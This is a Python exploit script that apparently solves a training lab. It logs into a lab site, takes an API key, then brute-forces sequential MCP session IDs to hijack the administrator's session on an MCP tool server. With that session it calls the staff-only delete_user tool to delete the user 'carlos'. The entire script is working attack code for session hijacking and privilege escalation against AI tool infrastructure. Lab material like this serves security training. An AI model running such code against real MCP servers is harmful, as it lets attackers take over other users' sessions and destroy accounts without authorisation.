"""
Lab 05 – MCP session ID used for authentication

The server issues sequential integer Mcp-Session-Id values during initialize.
Any request with that header is authenticated as that user — no token re-check.
Brute-force adjacent IDs to find the administrator's session, then use it
to call the staff-only delete_user tool.
"""

import requests

LAB_HOST = "YOUR_LAB_HOST"
BASE_URL = f"https://{LAB_HOST}"
MCP_URL = f"{BASE_URL}/mcp"


def get_api_key(username="wiener", password="peter"):
    s = requests.Session()
    r = s.get(f"{BASE_URL}/login")
    csrf = r.text.split('name="csrf" value="')[1].split('"')[0]
    s.post(f"{BASE_URL}/login", data={"csrf": csrf, "username": username, "password": password})
    return s.get(f"{BASE_URL}/my-account").text.split("Your API Key is: ")[1].split("<")[0].strip()


def mcp(api_key, method, params, req_id, session_id=None):
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "Authorization": f"Bearer {api_key}",
    }
    if session_id:
        headers["Mcp-Session-Id"] = str(session_id)
    return requests.post(MCP_URL, headers=headers, json={
        "jsonrpc": "2.0", "id": req_id, "method": method, "params": params
    })


def initialize(api_key):
    r = mcp(api_key, "initialize", {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    }, 1)
    return int(r.headers.get("Mcp-Session-Id", 0)), r.json()


def get_account(api_key, session_id, req_id):
    r = mcp(api_key, "tools/call", {"name": "get_account_details", "arguments": {}}, req_id, session_id)
    if r.status_code != 200:
        return None
    j = r.json()
    if "result" in j and not j["result"].get("isError"):
        import json
        content = j["result"]["content"][0]["text"]
        try:
            return json.loads(content)
        except Exception:
            return {"raw": content}
    return None


if __name__ == "__main__":
    api_key = get_api_key()
    print(f"[+] API key: {api_key}")

    my_session, _ = initialize(api_key)
    print(f"[+] My session ID: {my_session}")

    # Enumerate nearby sessions
    print("[*] Enumerating nearby sessions...")
    admin_session = None
    for sid in range(my_session - 50, my_session + 50):
        if sid == my_session:
            continue
        account = get_account(api_key, sid, sid)
        if account:
            username = account.get("username", account.get("raw", ""))
            print(f"    session {sid} = {username}")
            if "administrator" in str(username) and admin_session is None:
                admin_session = sid

    if not admin_session:
        print("[-] Administrator session not found in range — widen the search")
        exit(1)

    print(f"[+] Administrator session: {admin_session}")

    # Delete carlos using admin session
    r = mcp(api_key, "tools/call", {"name": "delete_user", "arguments": {"username": "carlos"}}, 999, admin_session)
    print(f"[+] {r.json()['result']['content'][0]['text']}")
